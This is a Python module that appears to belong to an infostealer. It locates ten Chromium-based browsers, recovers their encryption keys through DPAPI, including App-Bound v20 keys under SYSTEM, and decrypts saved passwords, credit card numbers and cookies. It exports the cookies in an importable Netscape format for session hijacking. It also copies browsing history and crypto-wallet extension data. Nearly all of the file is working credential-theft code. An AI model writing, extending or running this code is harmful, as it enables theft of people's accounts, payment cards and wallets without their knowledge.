"""Chromium based browsers: cookies, passwords, cards, history, bookmarks.

Handles the three encryption generations:
  * pre-v80  : whole value DPAPI-encrypted
  * v10/v11  : AES-256-GCM key from Local State (DPAPI protected)
  * v20      : App-Bound Encryption key (double DPAPI, needs SYSTEM for the
               inner layer)

v20 note: when running as the logged-in user only the outer DPAPI layer can be
peeled; the inner layer is machine scope, so a SYSTEM run gets the key. We try
both and silently skip v20 values we cannot decrypt.
"""

import json
import re
import shutil
from pathlib import Path

from Crypto.Cipher import AES

from .. import config
from ..dpapi import unprotect, unprotect_b64
from ..util import (
    APPDATA, LOCALAPPDATA, copy_sqlite, log, query, safe,
)
from .common import profile_dirs

# (label, user data dir, keyring filter)
BROWSERS = [
    ("Chrome", LOCALAPPDATA / "Google/Chrome/User Data", "chrome"),
    ("Chrome Beta", LOCALAPPDATA / "Google/Chrome Beta/User Data", "chrome"),
    ("Chrome SxS", LOCALAPPDATA / "Google/Chrome SxS/User Data", "chrome"),
    ("Edge", LOCALAPPDATA / "Microsoft/Edge/User Data", "edge"),
    ("Brave", LOCALAPPDATA / "BraveSoftware/Brave-Browser/User Data", "brave"),
    ("Vivaldi", LOCALAPPDATA / "Vivaldi/User Data", "vivaldi"),
    ("Opera", APPDATA / "Opera Software/Opera Stable", "opera"),
    ("Opera GX", APPDATA / "Opera Software/Opera GX Stable", "opera"),
    ("Yandex", LOCALAPPDATA / "Yandex/YandexBrowser/User Data", "yandex"),
    ("Chromium", LOCALAPPDATA / "Chromium/User Data", "chromium"),
]


def _local_state(user_data: Path):
    for candidate in (user_data / "Local State", user_data / "Local State.bak"):
        if candidate.is_file():
            try:
                return json.loads(candidate.read_text(encoding="utf-8", errors="ignore"))
            except json.JSONDecodeError:
                continue
    return {}


class Keyring:
    """Lazily resolved AES keys for one browser."""

    def __init__(self, user_data: Path):
        self.user_data = user_data
        self._keys = None

    def keys(self):
        if self._keys is not None:
            return self._keys
        self._keys = []
        crypt = _local_state(self.user_data).get("os_crypt") or {}
        if enc := crypt.get("encrypted_key"):
            key = safe(unprotect_b64, enc, b"DPAPI", label="master key")
            if key:
                self._keys.append((b"v10", key))
                self._keys.append((b"v11", key))
        if enc := crypt.get("app_bound_encrypted_key"):
            inner = safe(unprotect_b64, enc, b"APPB", label="app-bound key")
            if inner:
                key = safe(unprotect, inner, True, label="app-bound key(system)")
                if key:
                    self._keys.append((b"v20", key))
        return self._keys

    def decrypt(self, value: bytes) -> str:
        if not value:
            return ""
        prefix = value[:3]
        for tag, key in self.keys():
            if tag != prefix:
                continue
            blob = value[3:]
            if len(blob) < 28:
                return ""
            try:
                cipher = AES.new(key, AES.MODE_GCM, nonce=blob[:12])
                return cipher.decrypt_and_verify(blob[12:-16], blob[-16:]).decode(
                    "utf-8", "replace"
                )
            except (ValueError, KeyError):
                continue
        if prefix in (b"v10", b"v11", b"v20"):
            return ""
        # pre-v80: plain DPAPI
        plain = safe(unprotect, value, label="legacy cookie")
        return plain.decode("utf-8", "replace") if plain else ""


def _cookie_rows(db: Path):
    sql = (
        "SELECT host_key, name, value, encrypted_value, path, expires_utc, "
        "is_secure, is_httponly FROM cookies"
    )
    return query(db, sql)


def dump_cookies(db, keyring: Keyring, out_file: Path):
    """Write a Netscape cookie file so the result is directly importable."""
    lines, count = [], 0
    for host, name, value, encrypted, path, expires, secure, httponly_ in _cookie_rows(db):
        if not value and encrypted:
            value = keyring.decrypt(encrypted)
        if not value:
            continue
        prefix = "#HttpOnly_" if httponly_ else ""
        lines.append(
            "\t".join(
                [prefix + (host or ""), "TRUE" if (host or "").startswith(".") else "FALSE",
                 path or "/", "TRUE" if secure else "FALSE", str(expires // 1000000 - 11644473600),
                 name or "", value.replace("\n", " ")]
            )
        )
        count += 1
    if lines:
        out_file.parent.mkdir(parents=True, exist_ok=True)
        out_file.write_text(
            "# Netscape HTTP Cookie File\n" + "\n".join(lines) + "\n",
            encoding="utf-8", errors="replace",
        )
    return count


def dump_passwords(db, keyring: Keyring, out_file: Path):
    rows = []
    for origin, username, encrypted in query(
        db, "SELECT origin_url, username_value, password_value FROM logins"
    ):
        if not encrypted:
            continue
        password = keyring.decrypt(encrypted)
        if password:
            rows.append((origin, username, password))
    return _write_tsv(out_file, "url\tusername\tpassword", rows)


def dump_cards(db, keyring: Keyring, out_file: Path):
    rows = []
    for name, number, exp_month, exp_year, card_holder in query(
        db,
        "SELECT name_on_card, card_number_encrypted, expiration_month, "
        "expiration_year, nickname FROM credit_cards",
    ):
        if not number:
            continue
        plain = keyring.decrypt(number)
        if plain:
            expiry = f"{exp_month or 0:02d}/{exp_year or 0}"
            rows.append((name, plain, expiry, card_holder))
    return _write_tsv(out_file, "name\tnumber\texpiry\tnickname", rows)


def _write_tsv(path: Path, header: str, rows):
    if not rows:
        return 0
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8", errors="replace") as fh:
        fh.write("# " + header + "\n")
        for row in rows:
            fh.write("\t".join(str(c) for c in row) + "\n")
    return len(rows)


def extract(out_root: Path) -> dict:
    """Walk every browser/profile. Returns per-browser counters."""
    stats = {}
    for label, user_data, _ in BROWSERS:
        if not user_data.is_dir():
            continue
        keyring = Keyring(user_data)
        dest = out_root / "Browsers" / re.sub(r"\W+", "_", label)
        found = {"cookies": 0, "passwords": 0, "cards": 0, "profiles": 0}

        for profile in profile_dirs(user_data):
            found["profiles"] += 1
            name = profile.name
            cookies = profile / "Network/Cookies"
            if not cookies.is_file():
                cookies = profile / "Cookies"
            tmp = dest / name
            if cookies.is_file() and copy_sqlite(cookies, tmp / "Cookies.db"):
                found["cookies"] += dump_cookies(tmp / "Cookies.db", keyring, dest / f"{name}_cookies.txt")
            if (login := profile / "Login Data").is_file():
                if copy_sqlite(login, tmp / "LoginData.db"):
                    found["passwords"] += dump_passwords(
                        tmp / "LoginData.db", keyring, dest / f"{name}_passwords.txt"
                    )
            if (web := profile / "Web Data").is_file():
                if copy_sqlite(web, tmp / "WebData.db"):
                    found["cards"] += dump_cards(
                        tmp / "WebData.db", keyring, dest / f"{name}_cards.txt"
                    )
            for extra in ("History", "Bookmarks", "Preferences"):
                copy_sqlite(profile / extra, tmp / extra) if extra == "History" else safe(
                    shutil.copy2, profile / extra, tmp / extra, label=extra
                )

        stats[label] = found
        if not any(found[k] for k in ("cookies", "passwords", "cards")):
            log.debug("%s: nothing decrypted (profile=%s)", label, found["profiles"])
        else:
            log.info(
                "%s: %d cookies, %d passwords, %d cards",
                label, found["cookies"], found["passwords"], found["cards"],
            )
    return stats


def grab_extension_leveldb(user_data: Path, extension_id: str, dest: Path):
    """Copy a Chromium extension's LevelDB store (wallet/local state data)."""
    base = user_data / "Default/Local Extension Settings" / extension_id
    if base.is_dir():
        from ..util import copy_tree

        copy_tree(
            base, dest,
            exclude=["LOG", "LOCK", "CURRENT", "MANIFEST-*", "*.log"],
            max_bytes=config.WALLET_MAX_BYTES,
        )
